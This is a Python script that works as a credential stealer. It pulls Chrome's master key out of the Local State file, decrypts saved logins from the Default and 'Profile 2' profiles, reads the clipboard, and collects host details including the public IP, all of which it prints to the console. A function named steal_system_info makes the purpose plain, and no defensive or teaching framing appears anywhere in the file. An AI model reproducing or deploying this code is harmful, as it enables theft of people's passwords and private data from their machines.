import os
import json
import base64
import shutil
import sqlite3
import platform
import socket
import re
import uuid
import requests
import pyperclip
from win32crypt import CryptUnprotectData
from Crypto.Cipher import AES


def get_decryption_key():
    try:
        local_state_path = os.path.join(
            os.environ['USERPROFILE'],
            'AppData', 'Local', 'Google', 'Chrome', 'User Data', 'Local State'
        )

        with open(local_state_path, 'r', encoding='utf-8') as file:
            local_state = json.load(file)

        encrypted_key = base64.b64decode(
            local_state['os_crypt']['encrypted_key']
        )[5:]

        return CryptUnprotectData(encrypted_key, None, None, None, 0)[1]

    except Exception as e:
        print(f"[!] Failed to get decryption key: {e}")
        return None


def decrypt_password(password, master_key):
    try:
        if not password:
            return None

        if password.startswith(b'v10') or password.startswith(b'v11'):
            iv = password[3:15]
            encrypted_data = password[15:-16]
            cipher = AES.new(master_key, AES.MODE_GCM, iv)
            return cipher.decrypt(encrypted_data).decode(errors='ignore')

        return CryptUnprotectData(password, None, None, None, 0)[1].decode(errors='ignore')

    except Exception:
        # Silent fail is correct behavior here
        return None


def extract_browser_passwords():
    master_key = get_decryption_key()
    if not master_key:
        return []

    credentials = []
    profiles = ['Default', 'Profile 2']
    base_path = os.path.join(
        os.environ['USERPROFILE'],
        'AppData', 'Local', 'Google', 'Chrome', 'User Data'
    )

    for profile in profiles:
        login_db = os.path.join(base_path, profile, 'Login Data')
        if not os.path.exists(login_db):
            continue

        temp_db = f'LoginData_{profile}.db'

        try:
            shutil.copy2(login_db, temp_db)
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()

            cursor.execute(
                'SELECT origin_url, username_value, password_value FROM logins'
            )

            for url, username, encrypted_password in cursor.fetchall():
                password = decrypt_password(encrypted_password, master_key)
                if password:
                    credentials.append({
                        'profile': profile,
                        'url': url,
                        'username': username,
                        'password': password
                    })

        except Exception as e:
            print(f"[!] Error reading profile {profile}: {e}")

        finally:
            try:
                conn.close()
            except Exception:
                pass
            if os.path.exists(temp_db):
                os.remove(temp_db)

    return credentials


def capture_clipboard():
    try:
        return pyperclip.paste()
    except Exception:
        return None


def steal_system_info():
    try:
        info = {
            'platform': platform.system(),
            'platform-release': platform.release(),
            'platform-version': platform.version(),
            'architecture': platform.machine(),
            'hostname': socket.gethostname(),
            'ip-address': socket.gethostbyname(socket.gethostname()),
            'mac-address': ':'.join(re.findall('..', f'{uuid.getnode():012x}')),
            'processor': platform.processor(),
        }

        try:
            response = requests.get(
                'https://api.ipify.org?format=json',
                timeout=5
            )
            info['global-ip-address'] = response.json().get('ip', 'N/A')
        except Exception:
            info['global-ip-address'] = 'Unavailable'

        return info

    except Exception:
        print("[!] Error capturing system info")
        return {}


if __name__ == '__main__':

    passwords = extract_browser_passwords()
    print("Extracted Browser Credentials:")
    for cred in passwords:
        print('-' * 40)
        for k, v in cred.items():
            print(f"{k}: {v}")

    clipboard = capture_clipboard()
    if clipboard:
        print("\nClipboard Content:")
        print(clipboard)

    system_info = steal_system_info()
    print("\nSystem Information:")
    for k, v in system_info.items():
        print(f"{k}: {v}")
